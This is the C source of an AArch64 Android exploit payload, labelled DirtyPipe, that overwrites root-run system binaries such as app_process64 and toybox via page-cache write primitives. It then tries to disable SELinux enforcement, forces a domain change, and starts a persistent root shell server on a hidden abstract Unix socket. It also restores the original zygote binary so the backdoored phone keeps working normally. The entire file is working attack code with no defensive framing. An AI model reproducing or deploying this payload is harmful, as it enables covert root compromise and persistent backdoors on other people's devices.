/*
 * u466 DirtyPipe payload v2 — overwrites the first <=4095 bytes of a
 * root-exec'd, shell-readable ELF (targets: /system/bin/app_process64 via
 * zygote restart, or /system/bin/toybox via init exec). Byte0 of the target
 * is already 0x7f, so only bytes 1..N are written.
 *
 * No libc: raw AArch64 syscalls only.
 *
 * Flow:
 *   uid != 0                     -> exec saved original (/data/local/tmp/.orig)
 *   uid == 0 && no marker        -> takeover:
 *        log uid/domain/enforce to /data/local/tmp/u466_pl.log (best effort)
 *        try write "0" to /sys/fs/selinux/enforce
 *        fork#1: execve u466 rootserver
 *        fork#2: abstract probe socket \0u466p (accept loop writes "P")
 *        create marker .u466_done (best effort)
 *   ALWAYS (both cases): execve .orig with the ORIGINAL argv/envp
 *        -> the real binary runs in the same process (zygote keeps working,
 *           toybox chmod/rm keeps working; no restart loops)
 *   if that exec fails: mark .u466_attempted, exit 127
 */
typedef unsigned long ul;

#include "app64_lz4.h"
#define ORIG_LEN 20408


static long sc(ul n, ul a, ul b, ul c, ul d, ul e, ul f)
{
	register ul x0 __asm__("x0") = a;
	register ul x1 __asm__("x1") = b;
	register ul x2 __asm__("x2") = c;
	register ul x3 __asm__("x3") = d;
	register ul x4 __asm__("x4") = e;
	register ul x5 __asm__("x5") = f;
	register ul x8 __asm__("x8") = n;

	__asm__ volatile("svc 0"
			 : "+r"(x0)
			 : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
			 : "memory");
	return (long)x0;
}

static long slen(const char *s)
{
	long n = 0;

	while (s[n])
		n++;
	return n;
}

static void wstr(int fd, const char *s)
{
	if (fd >= 0)
		(void)sc(64, (ul)fd, (ul)s, (ul)slen(s), 0, 0, 0);
}

static void wnum(int fd, long v)
{
	char b[24];
	int i = 22;
	int neg = v < 0;

	if (fd < 0)
		return;
	if (neg)
		v = -v;
	b[23] = 0;
	if (v == 0)
		b[i--] = '0';
	while (v > 0 && i > 0) {
		b[i--] = (char)('0' + (v % 10));
		v /= 10;
	}
	if (neg)
		b[i--] = '-';
	wstr(fd, b + i + 1);
}

#define AT_FDCWD ((ul)-100)
#define O_WRCREATE (1 | 64 | 1024)	/* O_WRONLY|O_CREAT|O_APPEND */

static char **g_envp;



/* switch this process to an app domain that CAN exec /system/bin/sh.
 * zygote has `allow zygote appdomain:process dyntransition` — the same rule
 * that lets it specialize into app domains on every app start. */
static void setcon_untrusted(void)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 1, 0,
			  0, 0);	/* O_WRONLY */

	if (fd >= 0) {
		(void)sc(64, (ul)fd, (ul)"u:r:untrusted_app:s0", 20, 0, 0,
			 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	}
}

/*
 * Shell-uid handoff (uid2000 execs of patched app_process64: uiautomator
 * wrappers etc): the REAL app_process64 bytes live at
 * /data/local/tmp/.a64 (shell_data_file — shell CAN exec it), and a program
 * under /data/local/tmp resolves via the [unrestricted] linker namespace
 * (verified: ART starts). NO LD_LIBRARY_PATH — it poisons namespaces.
 */
static void handoff(char **argv, char **envp)
{
	char *na[20];
	int i, j = 0;

	na[j++] = (char *)"linker64";
	na[j++] = (char *)"/data/local/tmp/.a64";
	for (i = 1; argv[i] && j < 18; i++)
		na[j++] = argv[i];
	na[j] = 0;
	sc(221, (ul)"/system/bin/linker64", (ul)na, (ul)envp, 0, 0, 0);

	/* fallbacks */
	{
		const char *ot = "/data/local/tmp/.orig";
		char *a0 = argv[0] ? argv[0] : (char *)"";
		long l = 0;

		while (a0[l])
			l++;
		if (l >= 2 && a0[l - 1] == 'h' && a0[l - 2] == 's' &&
		    (l == 2 || a0[l - 3] == '/'))
			ot = "/data/local/tmp/.origsh";
		sc(221, (ul)ot, (ul)argv, (ul)envp, 0, 0, 0);
	}
	sc(93, 127, 0, 0, 0, 0, 0);
}

static void takeover(void)
{
	int lg, ef, at;
	long r;

	lg = (int)sc(56, AT_FDCWD, (ul)"/data/local/tmp/u466_pl.log",
		     O_WRCREATE, 0666, 0, 0);
	wstr(lg, "payload v2: uid0 takeover\n");

	at = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 0, 0, 0, 0);
	if (at >= 0) {
		char b[128];
		long n = sc(63, (ul)at, (ul)b, 127, 0, 0, 0);

		(void)sc(57, (ul)at, 0, 0, 0, 0, 0);
		if (n > 0) {
			wstr(lg, "domain: ");
			if (lg >= 0)
				(void)sc(64, (ul)lg, (ul)b, (ul)n, 0, 0, 0);
			wstr(lg, "\n");
		}
	}
	wstr(lg, "uid: ");
	wnum(lg, sc(174, 0, 0, 0, 0, 0, 0));
	wstr(lg, "\n");

	ef = (int)sc(56, AT_FDCWD, (ul)"/sys/fs/selinux/enforce", 1, 0, 0, 0);
	if (ef >= 0) {
		long w = sc(64, (ul)ef, (ul)"0", 1, 0, 0, 0);

		(void)sc(57, (ul)ef, 0, 0, 0, 0, 0);
		wstr(lg, w == 1 ? "enforce: WROTE 0\n" : "enforce: write fail\n");
	} else {
		wstr(lg, "enforce: open denied\n");
	}

	/*
	 * fork#1: INLINE root shell server on abstract socket \0u466.
	 * No dependency on exec'ing /data/local/tmp/u466 (denied in most
	 * root domains): directly exec /system/bin/sh per connection.
	 * sh-exec is the one privilege these target domains all allow
	 * (installd/netd/emcomd/logdeflatsvr/dubaid -> shell_exec).
	 */
	r = sc(220, 17, 0, 0, 0, 0, 0);	/* clone(SIGCHLD) = fork */
	if (r == 0) {
		long s, c, p;
		char sa[7];

		/* escape init's process-group kill across zygote restarts */
		(void)sc(157, 0, 0, 0, 0, 0, 0);	/* setsid */
		setcon_untrusted();	/* -> untrusted_app: can exec sh */
		s = sc(198, 1, 1, 0, 0, 0, 0);	/* AF_UNIX, SOCK_STREAM */
		sa[0] = 1;
		sa[1] = 0;
		sa[2] = 0;			/* abstract */
		sa[3] = 'u';
		sa[4] = '4';
		sa[5] = '6';
		sa[6] = '6';
		if (s >= 0 && sc(200, (ul)s, (ul)sa, 7, 0, 0, 0) == 0 &&
		    sc(201, (ul)s, 1, 0, 0, 0, 0) == 0) {
			for (;;) {
				c = sc(202, (ul)s, 0, 0, 0, 0, 0);
				if (c < 0)
					break;
				p = sc(220, 17, 0, 0, 0, 0, 0);
				if (p == 0) {
					char *sh[3];
					char **ev = g_envp;

					setcon_untrusted();	/* retry: may have
								 * failed in parent */
					sh[0] = (char *)"/system/bin/sh";
					sh[1] = (char *)"-i";
					sh[2] = 0;
					/* dup2 = dup3(fd,fd,0) on aarch64 */
					(void)sc(24, (ul)c, 0, 0, 0, 0, 0);
					(void)sc(24, (ul)c, 1, 0, 0, 0, 0);
					(void)sc(24, (ul)c, 2, 0, 0, 0, 0);
					if (c > 2)
						(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
					sc(221, (ul)"/system/bin/sh",
					   (ul)sh, (ul)ev, 0, 0, 0);
					(void)sc(64, (ul)c, (ul)"X", 1, 0,
						0, 0);
					sc(93, 127, 0, 0, 0, 0, 0);
				}
				(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
			}
		} else {
			wstr(lg, "server bind FAILED\n");
		}
		sc(93, 0, 0, 0, 0, 0, 0);
	}
	if (r < 0)
		wstr(lg, "fork1 FAILED\n");

	/* kmsg marker (best-effort signal #3: visible in logcat/dmesg) */
	{
		int k = (int)sc(56, AT_FDCWD, (ul)"/dev/kmsg", 1, 0, 0, 0);

		if (k >= 0) {
			wstr(k, "u466 payload v3 alive\n");
			(void)sc(57, (ul)k, 0, 0, 0, 0, 0);
		}
	}

	/* marker (best effort): later root execs skip straight to .orig */
	(void)sc(56, AT_FDCWD, (ul)"/data/local/tmp/.u466_done",
		 1 | 64 | 512, 0666, 0, 0);	/* O_WRONLY|O_CREAT|O_TRUNC */
	wstr(lg, "takeover done\n");
	if (lg >= 0)
		(void)sc(57, (ul)lg, 0, 0, 0, 0, 0);
}


/* ================= v9: relocate + self-restore + exit ================= */

void *memcpy(void *d, const void *s, unsigned long n)
{
	unsigned long i;
	char *dd = (char *)d;
	const char *ss = (const char *)s;

	for (i = 0; i < n; i++)
		dd[i] = ss[i];
	return d;
}

void *memset(void *d, int c, unsigned long n)
{
	unsigned long i;
	char *dd = (char *)d;

	for (i = 0; i < n; i++)
		dd[i] = (char)c;
	return d;
}

/* raw LZ4 block decompressor (host-validated against python-lz4) */
static long lz4_raw(const unsigned char *src, unsigned long sl,
		    unsigned char *dst)
{
	unsigned long i = 0, o = 0;

	while (i < sl) {
		unsigned long token = src[i++];
		unsigned long ll = token >> 4;
		unsigned long ml, moff, k, start;

		if (ll == 15) {
			unsigned long b;

			do {
				b = src[i++];
				ll += b;
			} while (b == 255);
		}
		for (k = 0; k < ll; k++)
			dst[o++] = src[i++];
		if (i >= sl)
			break;
		moff = src[i] | ((unsigned long)src[i + 1] << 8);
		i += 2;
		ml = token & 0xF;
		if (ml == 15) {
			unsigned long b;

			do {
				b = src[i++];
				ml += b;
			} while (b == 255);
		}
		ml += 4;
		start = o - moff;
		for (k = 0; k < ml; k++)
			dst[o++] = dst[start + k];
	}
	return (long)o;
}

static void v9_continue(void);
static unsigned long g_dest;
static unsigned char g_origbuf[20472];
static unsigned char curbuf[20408];
static int dw_step, dw_sock, dw_box_len, dw_have;
static char dw_box[64];
static char dw_stack[8192];

static long first_diff(const unsigned char *a, const unsigned char *b,
		       long n)
{
	long i;

	for (i = 0; i < n; i++)
		if (a[i] != b[i])
			return i;
	return -1;
}

/* load base of our own image, from auxv AT_PHDR (walk past envp) */
static unsigned long img_base(void)
{
	char **e = g_envp;
	unsigned long phdr = 0;

	while (*e)
		e++;
	e++;
	while (*e) {
		unsigned long t = (unsigned long)e[0];
		unsigned long v = (unsigned long)e[1];

		if (t == 0)
			break;
		if (t == 3) {		/* AT_PHDR */
			phdr = v;
			break;
		}
		e += 2;
	}
	if (!phdr)
		return 0;
	/* first PT_LOAD (phdr[0]): p_vaddr - p_offset == load base
	 * (ET_EXEC, offset==vaddr-0x400000). Elf64_Phdr: p_offset@8,
	 * p_vaddr@16. */
	return *(unsigned long *)(phdr + 16) -
	       *(unsigned long *)(phdr + 8);
}

static int in_zygote(void)
{
	char b[64];
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 0,
			 0, 0, 0);
	long n, i;

	if (fd < 0)
		return 0;
	n = sc(63, (ul)fd, (ul)b, 63, 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	if (n <= 0)
		return 0;
	for (i = 0; i + 6 <= n; i++)
		if (b[i] == 'z' && b[i + 1] == 'y' && b[i + 2] == 'g' &&
		    b[i + 3] == 'o' && b[i + 4] == 't' && b[i + 5] == 'e')
			return 1;
	return 0;
}

static void v9_hang(void)
{
	dw_step = 99;
	for (;;) {
		long ts[2];

		ts[0] = 0x7fffffff;
		ts[1] = 0;
		(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
	}
}

/* race-route sender: a CLONE_VM child sharing dw_step/dw_box/dw_sock */
static void dw_sender(void)
{
	for (;;) {
		int s = __atomic_load_n(&dw_step, __ATOMIC_ACQUIRE);

		if (s == 99)
			sc(93, 0, 0, 0, 0, 0, 0);
		if (s == 1 || s == 3) {
			(void)sc(206, (ul)dw_sock, (ul)dw_box,
				 (ul)dw_box_len, 0x8000, 0, 0);
			__atomic_store_n(&dw_step, s + 1, __ATOMIC_RELEASE);
		} else {
			(void)sc(124, 0, 0, 0, 0, 0, 0);	/* yield */
		}
	}
}

/*
 * Port of u466.c cc_dwrap, source = in-memory original (g_origbuf),
 * pthread -> raw clone(CLONE_VM). Writes ORIG_LEN bytes at offset 0 of
 * /system/bin/app_process64 through the kTLS page-cache primitive.
 * Returns 0 only after a full read-back verify.
 */
static int dwrap_restore(void)
{
	int tfd, s, pr[2], spa[2], iter, det = 1;
	char sa[16], info[40], drain[256], zeros[16];
	unsigned int al = 16;
	long pos, n, r, i;
	long size = ORIG_LEN;

	tfd = (int)sc(56, AT_FDCWD, (ul)"/system/bin/app_process64", 0, 0,
		      0, 0);
	if (tfd < 0)
		return 1;

	s = (int)sc(198, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (s < 0)
		return 1;
	for (i = 0; i < 16; i++)
		sa[i] = 0;
	sa[0] = 2;				/* AF_INET */
	sa[4] = 127;				/* 127.0.0.1 */
	sa[7] = 1;
	if (sc(200, (ul)s, (ul)sa, 16, 0, 0, 0) != 0 ||	/* bind */
	    sc(204, (ul)s, (ul)sa, (ul)&al, 0, 0, 0) != 0 ||	/* getsockname */
	    sc(203, (ul)s, (ul)sa, 16, 0, 0, 0) != 0)	/* connect self */
		return 1;
	if (sc(208, (ul)s, 6, 31, (ul)"tls", 4, 0) != 0)	/* TCP_ULP */
		return 1;
	memset(info, 0, sizeof(info));
	info[0] = 0x03;
	info[1] = 0x03;
	info[2] = 51;
	if (sc(208, (ul)s, 282, 1, (ul)info, 40, 0) != 0)	/* TLS_TX */
		return 1;
	dw_sock = s;
	memset(zeros, 0, sizeof(zeros));

	if (sc(59, (ul)pr, 0, 0, 0, 0, 0) != 0 ||	/* pipe2 */
	    sc(199, 1, 1, 0, (ul)spa, 0, 0) != 0)	/* socketpair */
		return 1;

	/* sender child (only needed for the race route) */
	r = sc(220, 0x100 | 0x200 | 0x400 | 17,
	       (ul)(dw_stack + 8192), 0, 0, 0, 0);
	if (r == 0)
		dw_sender();		/* never returns */
	dw_have = (r >= 0);

	for (iter = 0; iter < 20000; iter++) {
		long got, nxt, filler;

		got = sc(67, (ul)tfd, (ul)curbuf, (ul)size, 0, 0, 0);
		if (got != size)
			return 1;
		pos = first_diff(g_origbuf, curbuf, size);
		if (pos < 0) {
			dw_step = 99;
			return 0;	/* VERIFIED */
		}
		n = size - pos;
		if (n > 4096 - (pos & 4095))
			n = 4096 - (pos & 4095);

		if (det) {
			if (sc(62, (ul)tfd, (ul)pos, 0, 0, 0, 0) < 0)
				goto fail;
			if (sc(76, (ul)tfd, 0, (ul)pr[1], 0, (ul)n, 0) != n)
				goto no_progress;
			if (sc(76, (ul)pr[0], 0, (ul)s, 0, (ul)n, 2) != n)
				goto no_progress;
			if (sc(64, (ul)spa[0], (ul)zeros, 16, 0, 0, 0) != 16)
				goto no_progress;
			if (sc(76, (ul)spa[1], 0, (ul)pr[1], 0, 16, 0) != 16)
				goto no_progress;
			if (sc(76, (ul)pr[0], 0, (ul)s, 0, 16, 2) != 16)
				goto no_progress;
			if (sc(206, (ul)s, (ul)(g_origbuf + pos), (ul)n,
			       0x8000, 0, 0) != n)
				goto no_progress;
		} else {
			struct {
				char *b;
				ul l;
			} iov;

			if (!dw_have)
				goto fail;
			if (n > 15)
				n = 15;
			filler = 16 - n;
			dw_box[0] = 0x90;
			memcpy(dw_box + 1, g_origbuf + pos, (unsigned long)n);
			dw_box_len = (int)(n + 1);
			__atomic_store_n(&dw_step, 1, __ATOMIC_RELEASE);
			while (__atomic_load_n(&dw_step, __ATOMIC_ACQUIRE) != 2)
				(void)sc(124, 0, 0, 0, 0, 0, 0);
			if (sc(64, (ul)spa[0], (ul)zeros, (ul)filler, 0, 0,
			       0) != filler)
				goto fail;
			if (sc(62, (ul)tfd, (ul)pos, 0, 0, 0, 0) < 0)
				goto fail;
			if (sc(76, (ul)tfd, 0, (ul)pr[1], 0, (ul)n, 0) != n)
				goto fail;
			if (sc(76, (ul)spa[1], 0, (ul)pr[1], 0, (ul)filler,
			       0) != filler)
				goto fail;
			iov.b = zeros;
			iov.l = 1;
			if (sc(75, (ul)pr[1], (ul)&iov, 1, 0, 0, 0) != 1)
				goto fail;
			__atomic_store_n(&dw_step, 3, __ATOMIC_RELEASE);
			while (__atomic_load_n(&dw_step, __ATOMIC_ACQUIRE) != 4)
				(void)sc(124, 0, 0, 0, 0, 0, 0);
			if (sc(76, (ul)pr[0], 0, (ul)s, 0, (ul)(n + filler + 1),
			       0) != n + filler + 1)
				goto fail;
			__atomic_store_n(&dw_step, 0, __ATOMIC_RELEASE);
		}

		(void)sc(206, (ul)s, (ul)"Z", 1, 0, 0, 0);
		(void)sc(207, (ul)s, (ul)drain, 256, 0x40, 0, 0);

		if (det) {
			got = sc(67, (ul)tfd, (ul)curbuf, (ul)size, 0, 0, 0);
			nxt = (got == size) ? first_diff(g_origbuf, curbuf,
							size) : pos;
			if (nxt == pos)
				det = 0;	/* kernel <6.5: try race */
		}
		continue;
no_progress:
		if (det) {
			det = 0;
			continue;
		}
fail:
		dw_step = 99;
		return 1;
	}
	dw_step = 99;
	return 1;
}

/*
 * Copy our whole image (text+rodata+data+bss) into fresh anon RWX memory
 * (execmem is allowed for zygote/untrusted_app) and jump there. From that
 * point on the restore can rewrite every page of /system/bin/app_process64
 * without corrupting the code that is doing the rewriting.
 */
static int v9_relocate(void)
{
	extern char _end[];
	unsigned long base, img, dest, fn, i;
	char *s;

	base = img_base();
	if (!base || *(unsigned int *)base != 0x464C457FU)
		return -1;
	img = (unsigned long)_end - base;
	dest = (unsigned long)sc(222, 0, img, 7, 0x22, (ul)-1, 0);
	if ((long)dest < 0)
		return -1;
	s = (char *)base;
	for (i = 0; i + 8 <= img; i += 8)
		*(unsigned long *)(dest + i) =
			*(unsigned long *)(unsigned long)(s + i);
	for (; i < img; i++)
		((char *)dest)[i] = s[i];
	/* plant g_dest so relocated code can see it */
	*(unsigned long *)(dest + ((unsigned long)&g_dest - base)) = dest;
	fn = dest + ((unsigned long)v9_continue - base);
	__asm__ volatile("br %0" :: "r"(fn) : "memory");
	return -1;
}

/*
 * Root shell server on abstract \0u466. Must run in untrusted_app domain
 * (setcon here; retried per-connection in the child, v8 lesson). Text lives
 * in relocated anon memory, so the app64 restore cannot corrupt it.
 */
static void server_loop(void)
{
	long s, c, p;
	char sa[7];

	setcon_untrusted();
	s = sc(198, 1, 1, 0, 0, 0, 0);	/* AF_UNIX, SOCK_STREAM */
	sa[0] = 1;
	sa[1] = 0;
	sa[2] = 0;			/* abstract */
	sa[3] = 'u';
	sa[4] = '4';
	sa[5] = '6';
	sa[6] = '6';
	if (s >= 0 && sc(200, (ul)s, (ul)sa, 7, 0, 0, 0) == 0 &&
	    sc(201, (ul)s, 1, 0, 0, 0, 0) == 0) {
		for (;;) {
			c = sc(202, (ul)s, 0, 0, 0, 0, 0);
			if (c < 0)
				break;
			p = sc(220, 17, 0, 0, 0, 0, 0);
			if (p == 0) {
				char *sh[3];
				char **ev = g_envp;

				setcon_untrusted();	/* retry */
				sh[0] = (char *)"/system/bin/sh";
				sh[1] = (char *)"-i";
				sh[2] = 0;
				/* dup3(c,0/1/2,0) */
				(void)sc(24, (ul)c, 0, 0, 0, 0, 0);
				(void)sc(24, (ul)c, 1, 0, 0, 0, 0);
				(void)sc(24, (ul)c, 2, 0, 0, 0, 0);
				if (c > 2)
					(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
				sc(221, (ul)"/system/bin/sh", (ul)sh, (ul)ev,
				   0, 0, 0);
				(void)sc(64, (ul)c, (ul)"X", 1, 0, 0, 0);
				sc(93, 127, 0, 0, 0, 0, 0);
			}
			(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
		}
	}
	sc(93, 0, 0, 0, 0, 0, 0);
}

/*
 * Runs FROM relocated memory. Child (untrusted_app, has tcp_socket for
 * kTLS): restore app_process64 -> signal parent via pipe -> serve root
 * shell. Parent: on 'K' write proof marker and EXIT so init restarts the
 * REAL zygote -> system_server -> homescreen. On failure: serve anyway
 * (root + v8-style hang; force-reboot recovers).
 */
static void v9_continue(void)
{
	long n, r;
	int pfd[2];
	char st;
	int fd;

	n = lz4_raw(app64_lz4, sizeof(app64_lz4), g_origbuf);
	if (n != ORIG_LEN)
		v9_hang();

	if (sc(59, (ul)pfd, 0, 0, 0, 0, 0) != 0)	/* pipe2 */
		v9_hang();

	r = sc(220, 17, 0, 0, 0, 0, 0);		/* fork */
	if (r == 0) {
		(void)sc(57, (ul)pfd[0], 0, 0, 0, 0, 0);
		(void)sc(157, 0, 0, 0, 0, 0, 0);	/* setsid */
		setcon_untrusted();		/* -> untrusted_app: sockets */
		if (dwrap_restore() != 0) {
			st = 'F';
			(void)sc(64, (ul)pfd[1], (ul)&st, 1, 0, 0, 0);
			server_loop();		/* root even on failure */
		}
		st = 'K';
		(void)sc(64, (ul)pfd[1], (ul)&st, 1, 0, 0, 0);
		(void)sc(57, (ul)pfd[1], 0, 0, 0, 0, 0);
		server_loop();			/* never returns */
	}
	if (r < 0)
		v9_hang();

	/* parent: wait for the restore verdict */
	(void)sc(57, (ul)pfd[1], 0, 0, 0, 0, 0);
	if (sc(63, (ul)pfd[0], (ul)&st, 1, 0, 0, 0) != 1)
		st = 'F';
	(void)sc(57, (ul)pfd[0], 0, 0, 0, 0, 0);

	if (st != 'K') {
		/* restore failed: keep root available, hang like v8 */
		server_loop();
		v9_hang();
	}

	/* proof marker: zygote may write dalvikcache */
	fd = (int)sc(56, AT_FDCWD, (ul)"/data/dalvik-cache/u466.ok",
		     1 | 64 | 512, 0700, 0, 0);
	if (fd >= 0)
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	{
		int k = (int)sc(56, AT_FDCWD, (ul)"/dev/kmsg", 1, 0, 0, 0);

		if (k >= 0) {
			wstr(k, "u466 payload v9: app64 restored, exiting\n");
			(void)sc(57, (ul)k, 0, 0, 0, 0, 0);
		}
	}
	sc(93, 0, 0, 0, 0, 0, 0);	/* exit(0) -> init restarts zygote */
	v9_hang();			/* unreachable */
}

/*
 * The C prologue would adjust sp BEFORE any inline asm could read the
 * kernel's entry stack (argc/argv live there) — so _start is pure
 * file-scope assembly: no prologue, sp still holds argc when handed to
 * pw_main as x0.
 */
__asm__(
	".global _start\n"
	".type _start, %function\n"
	"_start:\n"
	"	mov x0, sp\n"
	"	b pw_main\n"
);

void pw_main(unsigned long entry_sp)
{
	ul argv_ul, envp_ul;
	long argc, uid, mk;
	char **argv, **envp;

	argc = *(long *)entry_sp;
	argv = (char **)(entry_sp + 8);
	envp = argv + argc + 1;
	argv_ul = (ul)argv;
	envp_ul = (ul)envp;
	g_envp = envp;

	(void)sc(146, 0, 0, 0, 0, 0, 0);	/* setuid(0) */
	(void)sc(144, 0, 0, 0, 0, 0, 0);	/* setgid(0) */

	uid = sc(174, 0, 0, 0, 0, 0, 0);
	if (uid == 0) {
		/* v9: only the zygote-restart path takes over. Relocate to
		 * anon memory, fork the root server, restore app_process64
		 * from the embedded original, then EXIT: init restarts the
		 * REAL zygote -> system_server -> homescreen loads. The
		 * setsid'd server keeps listening => root shell available
		 * on a fully working phone. Failure -> hang (v8 fallback). */
		if (!in_zygote())
			sc(93, 0, 0, 0, 0, 0, 0);	/* uid0, not zygote */
		if (v9_relocate() != 0)
			v9_hang();
		v9_continue();		/* no return */
	}

	/*
	 * Passthrough (also used by uid2000 spawns of patched sh/toybox):
	 *  - argv0 contains "app_process" (uiautomator/pm wrappers exec it):
	 *    the REAL app_process64 bytes live at /data/local/tmp/.a64,
	 *    so run them through linker64 ([unrestricted] namespace).
	 *  - argv0 is "sh"/".../sh" -> saved mksh (.origsh)
	 *  - anything else -> saved toybox (.orig)
	 */
	{
		char *a0 = argv[0] ? argv[0] : (char *)"";
		long l = 0, i;

		while (a0[l])
			l++;
		for (i = 0; i + 11 <= l; i++) {
			if (a0[i] == 'a' && a0[i + 1] == 'p' &&
			    a0[i + 2] == 'p' && a0[i + 3] == '_' &&
			    a0[i + 4] == 'p' && a0[i + 5] == 'r' &&
			    a0[i + 6] == 'o' && a0[i + 7] == 'c' &&
			    a0[i + 8] == 'e' && a0[i + 9] == 's' &&
			    a0[i + 10] == 's')
				handoff(argv, envp);	/* no return */
		}
		if (l >= 2 && a0[l - 1] == 'h' && a0[l - 2] == 's' &&
		    (l == 2 || a0[l - 3] == '/'))
			sc(221, (ul)"/data/local/tmp/.origsh", argv_ul,
			   envp_ul, 0, 0, 0);
		else
			sc(221, (ul)"/data/local/tmp/.orig", argv_ul,
			   envp_ul, 0, 0, 0);
	}

	/* only reached if .orig is missing/unexecutable */
	(void)sc(56, AT_FDCWD, (ul)"/data/local/tmp/.u466_attempted",
		 O_WRCREATE, 0666, 0, 0);
	sc(93, 127, 0, 0, 0, 0, 0);
}
